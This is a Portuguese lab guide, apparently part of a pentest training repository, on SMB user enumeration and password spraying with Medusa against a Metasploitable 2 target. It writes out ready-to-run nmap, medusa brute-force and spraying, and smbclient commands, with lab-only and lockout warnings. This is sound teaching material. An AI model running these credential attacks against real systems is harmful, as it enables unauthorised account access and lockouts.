# 04 — Cenário 3: Password Spraying em SMB (Medusa)

> **Aviso:** Execute este cenário apenas em ambiente isolado, próprio e autorizado. Não execute contra sistemas de terceiros. Ataques de spraying podem causar bloqueio de contas (lockout) mesmo em ambientes de teste.

## Objetivo

Demonstrar enumeração de usuários SMB e password spraying com Medusa, utilizando o módulo `smbnt`, para identificar contas com senhas fracas em um alvo de laboratório.

## Contexto

- **Alvo:** Metasploitable 2 (`<IP_ALVO>`)
- **Serviço:** Samba/SMB — portas 139/tcp e 445/tcp
- **Módulo Medusa:** `smbnt` (no Medusa 2.3; verifique com `medusa -d`)
- **Wordlists:** [`../wordlists/usuarios_smb.txt`](../wordlists/usuarios_smb.txt), [`../wordlists/senhas_smb.txt`](../wordlists/senhas_smb.txt)
- **Credenciais de laboratório:** `msfadmin` (DEFAULT do Metasploitable 2)

## Enumeração de usuários

Antes do spraying, enumere usuários expostos pelo serviço SMB:

```bash
nmap -Pn -p 139,445 --script smb-enum-users <IP_ALVO>
```

A enumeração ajuda a construir uma lista de usuários realista. A wordlist `usuarios_smb.txt` deste repositório é uma lista didática baseada em contas comuns do laboratório.

<!-- CAPTURA: saída do nmap smb-enum-users -->

## Comando esperado (password spraying)

No password spraying, testa-se **uma senha contra múltiplos usuários**, reduzindo o risco de lockout por conta em comparação com força bruta tradicional por usuário:

```bash
export ALVO=<IP_ALVO>
medusa -h "$ALVO" -U wordlists/usuarios_smb.txt -p msfadmin -M smbnt -m GROUP:LOCAL -L -t 5 -F
```

Parâmetros relevantes:

| Parâmetro | Função |
|---|---|
| `-h` | Host alvo |
| `-U` | Arquivo com lista de usuários |
| `-p` | Senha única para spraying (use `-P` para lista de senhas, com cautela) |
| `-M smbnt` | Módulo SMB NT |
| `-m GROUP:LOCAL` | Grupo local para autenticação |
| `-L` | Paraleliza os logins usando um usuário por thread (o padrão é processar um usuário inteiro antes de prosseguir). Neste cenário, o efeito de *password spraying* vem do uso de senha única (`-p`) com lista de usuários (`-U`); `-L` apenas distribui os usuários entre threads. |
| `-t 5` | 5 threads |
| `-F` | Interrompe ao encontrar a primeira credencial válida |

> **Nota de compatibilidade:** alguns tutoriais antigos citam o módulo `smb`. No Medusa 2.3 do Kali, o módulo correto é `smbnt`. Verifique com `medusa -d`.

**Variante opcional — força bruta por lista de senhas (diferente de spraying):**

```bash
medusa -h "$ALVO" -U wordlists/usuarios_smb.txt -P wordlists/senhas_smb.txt -M smbnt -m GROUP:LOCAL -t 5 -F
```

Nesta variante, `-P` substitui `-p` e o Medusa testa múltiplas senhas para os usuários informados. Isso **não** caracteriza password spraying (que usa uma única senha contra vários usuários); o risco de lockout por conta tende a ser maior, portanto use apenas com cautela no laboratório.

## Script de apoio

O script [`../scripts/ataque_smb_spray.sh`](../scripts/ataque_smb_spray.sh) automatiza a execução:

```bash
export ALVO=<IP_ALVO>
export SENHA_SPRAY=msfadmin
chmod +x scripts/ataque_smb_spray.sh
./scripts/ataque_smb_spray.sh
```

O script valida a wordlist de usuários, imprime o comando completo e utiliza `SENHA_SPRAY` com default `msfadmin` (DEFAULT do laboratório).

## Validação de acesso

Ao identificar uma credencial válida, valide com `smbclient`:

```bash
smbclient -L //<IP_ALVO> -U <USUARIO_ENCONTRADO>
# ou acesso a um compartilhamento específico
smbclient //<IP_ALVO>/tmp -U <USUARIO_ENCONTRADO>
```

## Evidências (PENDENTE)

Nenhum comando foi executado na criação deste repositório. Preencha após a execução real no laboratório.

| Evidência | Status | Arquivo esperado |
|---|---|---|
| Enumeração de usuários SMB via Nmap | PENDENTE | `images/03-smb-enum.png` |
| Execução do Medusa (smbnt) com credencial identificada | PENDENTE | `images/03-smb-medusa.png` |
| Validação de acesso com `smbclient` | PENDENTE | `images/03-smb-validacao.png` |

<!-- CAPTURA: nmap -Pn -p 139,445 --script smb-enum-users <IP_ALVO> -->
<!-- CAPTURA: execução do medusa/ataque_smb_spray.sh mostrando credencial encontrada -->
<!-- CAPTURA: smbclient listando compartilhamentos ou acessando recurso -->

## Avisos importantes

- **Lockout:** políticas de bloqueio de conta podem ser acionadas por tentativas repetidas. Em ambientes corporativos, isso pode causar indisponibilidade; em laboratório, confirme o comportamento esperado antes de aumentar threads ou wordlists.
- **SMBv1:** o Metasploitable 2 utiliza implementações antigas de SMB; não replique essa configuração fora do laboratório.
- Consulte [`05-mitigacoes.md`](05-mitigacoes.md) para contramedidas.
